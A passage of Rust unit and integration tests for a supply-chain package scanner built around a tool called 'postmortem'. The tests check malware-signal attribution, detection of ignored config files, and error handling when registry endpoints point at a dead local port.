                "v0.1.0",
                module,
                ReasonCode::MalwareSignal,
            ),
        ] {
            let findings = scanner()
                .scan(&input(kind, name, version, Some(&archive)))
                .await
                .unwrap();
            let own = |f: &&Finding| {
                f.raw
                    .get("dependency")
                    .and_then(|d| d.as_str())
                    .is_some_and(|d| d.starts_with(name))
            };
            assert!(
                findings.iter().filter(own).any(|f| f.code == code),
                "{kind}: no {code:?} attributed to {name} in {findings:?}"
            );
        }
    }

    #[test]
    fn postmortems_ignored_config_warning_is_recognised() {
        // postmortem 2.9.2's stderr for `endpoints: { cratez = … }`.
        let stderr = "warn: ignoring /w/.postmortem/config.yml — parsing /w/.postmortem/config.yml: \
                      network.endpoints: unknown field `cratez`, expected one of `npm`, …\n\
                      warn: continuing with defaults; any `network` overrides in it are NOT applied";
        assert!(PostmortemScanner::config_was_ignored(stderr));
        assert!(!PostmortemScanner::config_was_ignored(
            "note: no GitHub token — using the anonymous GitHub API (60 req/h)."
        ));
    }

    /// Against the real binary, no network needed: every endpoint points at a
    /// dead port. The crate is answered without its bytes, the config is
    /// applied (a `resolve-failed`, not the public crates.io), and the miss is
    /// an error rather than a clean. A key postmortem does not know makes it
    /// ignore the file, which the scanner refuses.
    #[tokio::test]
    async fn the_real_postmortem_online_reads_the_written_endpoints() {
        if !subprocess::command_exists(Path::new("postmortem")) {
            eprintln!("postmortem not on PATH; skipped");
            return;
        }
        // An older binary's path: the coordinate alone, no artifact.
        let mut s = PostmortemScanner {
            reads_crate_code: false,
            ..online()
        };
        for key in ["crates", "github"] {
            s.endpoints.insert(key.into(), "http://127.0.0.1:9".into());
        }
        let cargo = input(RegistryKind::Cargo, "serde", "1.0.228", None);
        let r = s.scan(&cargo).await;
        assert!(matches!(r, Err(ScannerError::Upstream(_))), "{r:?}");

        s.endpoints
            .insert("not_a_postmortem_key".into(), "http://127.0.0.1:9".into());
        let r = s.scan(&cargo).await;
        assert!(matches!(r, Err(ScannerError::Other(_))), "{r:?}");
    }
}
